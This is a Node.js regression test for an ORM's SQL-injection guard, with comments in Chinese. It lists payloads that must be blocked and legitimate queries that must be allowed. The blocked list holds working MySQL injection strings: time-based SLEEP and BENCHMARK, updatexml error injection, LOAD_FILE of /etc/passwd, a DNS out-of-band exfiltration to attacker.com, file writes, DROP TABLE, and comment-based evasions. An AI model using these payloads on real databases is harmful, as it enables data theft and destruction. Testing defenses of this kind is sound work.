/**
 * SQL 注入防护回归验证脚本（v1.4.0）
 * 用法：node test-sql-guard.js
 * 说明：不连接任何数据库（构造函数被跳过，仅复用原型方法），符合项目"禁止连接数据库"规范
 * 覆盖：注入分类图六大通道（联合/报错/布尔/时间/堆叠/带外）+ 结构性语法位（ORDER BY/LIMIT/GROUP BY/HAVING）
 *       + 常见绕过手法（大小写、块注释、版本注释、AND 换与号、换行注释）+ 业务合法 SQL 不误伤
 */
const HMysql = require('./dist/h-mysql.js');

// 不执行构造函数（构造函数会尝试连接数据库），仅复用原型上的防护方法与链式方法
function makeInstance(sqlGuard) {
    let inst = Object.create(HMysql.prototype);
    inst.config = { sqlGuard: sqlGuard };
    inst.sqlObj = {}; // 链式方法需要 sqlObj 初始容器
    return inst;
}

// ORM 链式方法（order/limit/page/group/having 等）由 mixin 在构造时拷贝到实例上，
// 必须走真实构造函数；mysql2 连接池为懒连接（createPool 不发起真实网络连接，查询才触库），假配置下安全
function makeOrmInstance() {
    let inst = new HMysql({
        host: '127.0.0.1',
        port: 39999,
        database: 'sql_guard_test',
        user: 'guard',
        password: 'guard',
        isPool: true,
        isDebug: true,
        sqlGuard: true
    });
    inst.sqlObj = {}; // 重置为干净容器，保证用例互不干扰
    return inst;
}

let passCount = 0;
let failCount = 0;

// ============ 一、框架层：应当拦截的用例（SQL 注入攻击载荷） ============
let blockCases = [
    // —— 时间盲注 ——
    { name: '本次真实攻击（堆叠语句 + SLEEP）', sql: "SELECT o.* FROM sports_order o LEFT JOIN sports_user u ON o.user_id=u.id WHERE o.delete_time='' AND (o.order_number LIKE '%1'; SELECT SLEEP(2)#%' OR u.nickname LIKE '%1'; SELECT SLEEP(2)#%')" },
    { name: '单语句时间盲注（OR SLEEP）', sql: "SELECT * FROM sports_user WHERE nickname LIKE '%1%' OR SLEEP(5) OR '1'" },
    { name: 'BENCHMARK 时间盲注', sql: "SELECT * FROM sports_user WHERE id=1 AND BENCHMARK(5000000, MD5('x'))" },
    { name: 'IF+SUBSTR 时间盲注（ORDER BY 位）', sql: "SELECT * FROM sports_order ORDER BY IF(SUBSTR(user(),1,1)='r',1,SLEEP(3))" },
    // —— 报错注入（v1.4.0 新增规则）——
    { name: 'updatexml 报错注入', sql: "SELECT * FROM sports_user WHERE id=1 AND updatexml(1,concat(0x7e,(SELECT @@version),0x7e),1)-- -" },
    { name: 'extractvalue 报错注入', sql: "SELECT * FROM sports_user WHERE id=1 AND extractvalue(1,concat(0x7e,(SELECT user()),0x7e))" },
    { name: 'floor(rand()) 主键冲突报错注入', sql: "SELECT * FROM sports_user WHERE id=1 AND (SELECT 1 FROM (SELECT count(*),concat(user(),floor(rand(0)*2))x FROM sports_user GROUP BY x)a)" },
    // —— 带外 / 文件操作 ——
    { name: 'LOAD_FILE 文件读取', sql: "SELECT LOAD_FILE('/etc/passwd')" },
    { name: 'LOAD_FILE DNS 带外', sql: "SELECT * FROM sports_user WHERE id=1 AND LOAD_FILE(concat('\\\\\\\\',user(),'.attacker.com\\\\a'))" },
    { name: 'INTO OUTFILE 文件写入', sql: "SELECT * FROM sports_user INTO OUTFILE '/tmp/out'" },
    { name: 'INTO DUMPFILE 文件写入', sql: "SELECT * FROM sports_user INTO DUMPFILE '/tmp/out'" },
    { name: 'LOAD DATA 文件导入（v1.4.0 新增规则）', sql: "SELECT * FROM sports_user WHERE id=1 AND 0 UNION LOAD DATA INFILE '/etc/passwd' INTO TABLE t" },
    // —— 堆叠查询 ——
    { name: '堆叠语句 DROP TABLE', sql: "DELETE FROM sports_tmp WHERE id=1; DROP TABLE sports_tmp" },
    { name: '堆叠语句 INSERT（写管理员）', sql: "SELECT * FROM sports_user WHERE id=1; INSERT INTO sports_admin VALUES(1,'x')" },
    // —— 系统库探测（v1.4.0 新增规则）——
    { name: 'information_schema 结构级探测（联合注入取表结构）', sql: "SELECT * FROM sports_user WHERE id='1' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()-- -" },
    { name: 'GET_LOCK 锁挂起', sql: "SELECT * FROM sports_user WHERE id=1 AND GET_LOCK('x',100)" },
    // —— 布尔盲注恒真式 ——
    { name: '恒真式注入（OR 1=1）', sql: "SELECT * FROM sports_user WHERE 1=1 AND (nickname LIKE '%%' OR 1=1 #)" },
    { name: '恒真式注入（AND 1=1，v1.4.0 新增规则）', sql: "SELECT * FROM sports_user WHERE nickname='a' AND 1=1 UNION SELECT user(),2,3" },
    // 说明：布尔盲注的子查询比较形态（如 AND (SELECT substr(user(),1,1))='r'）与业务合法子查询无法在模式层区分，
    // 不做规则拦截；其前置条件（逃逸字符串字面量）已被 ORM 全值转义根治，属于不可达向量
    // —— 绕过手法（结构视图天然免疫，逐类验证）——
    { name: '大小写混淆（sLeEp）', sql: "SELECT * FROM sports_user WHERE id=1 AND sLeEp(5)" },
    { name: '/**/ 代替空格（OR/**/SLEEP）', sql: "SELECT * FROM sports_user WHERE id=1 OR/**/SLEEP(5)" },
    { name: '版本注释隐藏 SLEEP', sql: "SELECT * FROM sports_user WHERE id=1 AND /*!50000 SLEEP(5)*/" },
    { name: 'AND 换成 && 绕过', sql: "SELECT * FROM sports_user WHERE id=1 && SLEEP(5)" },
    { name: '换行注释绕过（URL 解码后 # + 换行拆行带出 LOAD_FILE）', sql: "SELECT * FROM sports_user WHERE name='1' UNION#\nSELECT LOAD_FILE('/etc/passwd'),2,3-- -" },
    { name: '双写注释符绕过（/**//**/）', sql: "SELECT * FROM sports_user WHERE id=1/**//**/AND SLEEP(5)" }
];

// ============ 二、框架层：不应拦截的用例（正常业务 SQL） ============
let allowCases = [
    { name: '中文关键词搜索（含双引号）', sql: 'SELECT * FROM sports_user WHERE nickname LIKE \'%羽毛球"单打"%\'' },
    { name: '关键词含 # 与 --（字面量内）', sql: "SELECT * FROM sports_user WHERE remark LIKE '%a#b--c%'" },
    { name: 'WHERE 1=1 前缀写法（业务 11 处合法形态）', sql: "SELECT * FROM sports_order WHERE 1=1 AND status='1'" },
    { name: 'OR 1=1 出现在字符串字面量内', sql: "SELECT * FROM sports_user WHERE remark LIKE '%OR 1=1%'" },
    { name: 'AND 1=1 出现在字符串字面量内（v1.4.0 不误伤验证）', sql: "SELECT * FROM sports_user WHERE remark LIKE '%AND 1=1%'" },
    { name: 'SLEEP 出现在字符串字面量内（v1.4.0 不误伤验证）', sql: "SELECT * FROM sports_user WHERE remark LIKE '%SLEEP(5)%'" },
    { name: 'updatexml 出现在字符串字面量内（v1.4.0 不误伤验证）', sql: "SELECT * FROM sports_user WHERE remark LIKE '%updatexml(1,concat(0x7e,user()))%'" },
    { name: 'information_schema 出现在字符串字面量内（v1.4.0 语义调整验证）', sql: "SELECT * FROM sports_user WHERE remark LIKE '%information_schema%'" },
    { name: '字符串字面量内含分号', sql: "SELECT * FROM sports_user WHERE remark LIKE '%a;b%'" },
    { name: "单引号转义（\\'）", sql: "SELECT * FROM sports_user WHERE nickname LIKE '%it\\'s%'" },
    { name: '双引号字符串内 OR 1=1', sql: 'SELECT * FROM sports_user WHERE remark = "OR 1=1"' },
    { name: 'SQL 结构级行注释 -- 与 #', sql: "SELECT * FROM sports_user WHERE status='1' -- 备注说明\n# 另一行注释" },
    { name: 'monitor 模块合法 UNION ALL 表级拼接（业务真实形态）', sql: "SELECT COUNT(*) AS total FROM (SELECT id FROM sports_log_2024 UNION ALL SELECT id FROM sports_log_2025) AS t WHERE 1=1" },
    { name: 'JOIN 子查询（SELECT ...）形态（bills/book 业务真实形态）', sql: "SELECT a.* FROM sports_book a INNER JOIN (SELECT user_id, MAX(id) AS mid FROM sports_order GROUP BY user_id) b ON a.id = b.mid WHERE a.delete_time=''" },
    { name: 'HAVING 聚合表达式（业务合法形态）', sql: "SELECT user_id, COUNT(*) AS c FROM sports_order WHERE delete_time='' GROUP BY user_id HAVING count(*) > 1" }
];

// ============ 三、ORM 链路层：order/limit/page/group/having 结构位校验 ============
// 应当拒绝（抛错）的链式调用 —— 结构性语法位无法值转义，v1.4.0 新增白名单/数值化防护
let ormBlockCases = [
    { name: "order('id desc; DROP TABLE x')", call: () => makeOrmInstance().order('id desc; DROP TABLE x') },
    { name: "order('if(substr(user(),1,1)=chr(114),1,sleep(3))')", call: () => makeOrmInstance().order("if(substr(user(),1,1)='r',1,sleep(3))") },
    { name: "order('id,(SELECT password FROM sports_admin)')", call: () => makeOrmInstance().order('id,(SELECT password FROM sports_admin)') },
    { name: "order(\"id,'a\")", call: () => makeOrmInstance().order("id,'a") },
    { name: "limit('abc')", call: () => makeOrmInstance().limit('abc') },
    { name: "limit(1, 'x')", call: () => makeOrmInstance().limit(1, 'x') },
    { name: 'limit(-1)', call: () => makeOrmInstance().limit(-1) },
    { name: "limit('1; DROP TABLE t')", call: () => makeOrmInstance().limit('1; DROP TABLE t') },
    { name: "page('x', 10)", call: () => makeOrmInstance().page('x', 10) },
    { name: 'page(-5, 10)', call: () => makeOrmInstance().page(-5, 10) },
    { name: "group('id; DROP TABLE t')", call: () => makeOrmInstance().group('id; DROP TABLE t') },
    { name: "having('count(*)>1; DROP TABLE t')", call: () => makeOrmInstance().having('count(*)>1; DROP TABLE t') }
];

// 不应拒绝的链式调用 —— 业务全部合法形态
let ormAllowCases = [
    { name: "order('order_id = 0, order_id asc')（user.js:3811 真实形态）", call: () => makeOrmInstance().order('order_id = 0, order_id asc') },
    { name: "order('`rank` asc')（反引号字段名）", call: () => makeOrmInstance().order('`rank` asc') },
    { name: "order('m.start_time desc')（别名前缀）", call: () => makeOrmInstance().order('m.start_time desc') },
    { name: "order('id desc')（普通形态）", call: () => makeOrmInstance().order('id desc') },
    { name: "order(['id', 'asc'])（数组形态）", call: () => makeOrmInstance().order(['id', 'asc']) },
    { name: "group('stage_id')（纯标识符）", call: () => makeOrmInstance().group('stage_id') },
    { name: "having('count(*) > 1')（聚合表达式）", call: () => makeOrmInstance().having('count(*) > 1') },
    { name: "limit('10', '20')（数字字符串兼容）", call: () => makeOrmInstance().limit('10', '20') },
    { name: "page('2', '20')（数字字符串兼容）", call: () => makeOrmInstance().page('2', '20') },
    { name: 'page(2, 20)（数字）', call: () => makeOrmInstance().page(2, 20) }
];

console.log('========== 一、框架层：应拦截用例（攻击载荷）==========');
for (let c of blockCases) {
    let blocked = false;
    let reason = '';
    try {
        makeInstance(true)._checkSqlGuard(c.sql);
    } catch (e) {
        blocked = true;
        reason = String(e.message).split('\n')[0];
    }
    if (blocked) {
        passCount++;
        console.log('[拦截成功] ' + c.name + ' | ' + reason);
    } else {
        failCount++;
        console.log('[漏拦] ' + c.name);
    }
}

console.log('');
console.log('========== 二、框架层：不应拦截用例（正常业务 SQL）==========');
for (let c of allowCases) {
    let ok = true;
    let err = '';
    try {
        makeInstance(true)._checkSqlGuard(c.sql);
    } catch (e) {
        ok = false;
        err = String(e.message).split('\n')[0];
    }
    if (ok) {
        passCount++;
        console.log('[正常放行] ' + c.name);
    } else {
        failCount++;
        console.log('[误拦] ' + c.name + ' | ' + err);
    }
}

console.log('');
console.log('========== 三、ORM 链路层：应拒绝用例（结构位注入）==========');
for (let c of ormBlockCases) {
    let blocked = false;
    let reason = '';
    try {
        c.call();
    } catch (e) {
        blocked = true;
        reason = String(e.message).split('\n')[0];
    }
    if (blocked) {
        passCount++;
        console.log('[拒绝成功] ' + c.name + ' | ' + reason);
    } else {
        failCount++;
        console.log('[漏拦] ' + c.name);
    }
}

console.log('');
console.log('========== 四、ORM 链路层：不应拒绝用例（业务合法形态）==========');
for (let c of ormAllowCases) {
    let ok = true;
    let err = '';
    try {
        c.call();
    } catch (e) {
        ok = false;
        err = String(e.message).split('\n')[0];
    }
    if (ok) {
        passCount++;
        console.log('[正常放行] ' + c.name);
    } else {
        failCount++;
        console.log('[误拒] ' + c.name + ' | ' + err);
    }
}

console.log('');
console.log('========== 防护开关测试（sqlGuard: false）==========');
let switchOk = true;
try {
    makeInstance(false)._checkSqlGuard("SELECT * FROM t WHERE id=1; SELECT SLEEP(2)#");
} catch (e) {
    switchOk = false;
}
if (switchOk) {
    passCount++;
    console.log('[正常放行] sqlGuard=false 时攻击载荷也放行（开关生效）');
} else {
    failCount++;
    console.log('[失败] sqlGuard=false 仍被拦截（开关未生效）');
}

console.log('');
console.log('========== 结果汇总 ==========');
console.log('通过：' + passCount + '，失败：' + failCount);
process.exit(failCount > 0 ? 1 : 0);
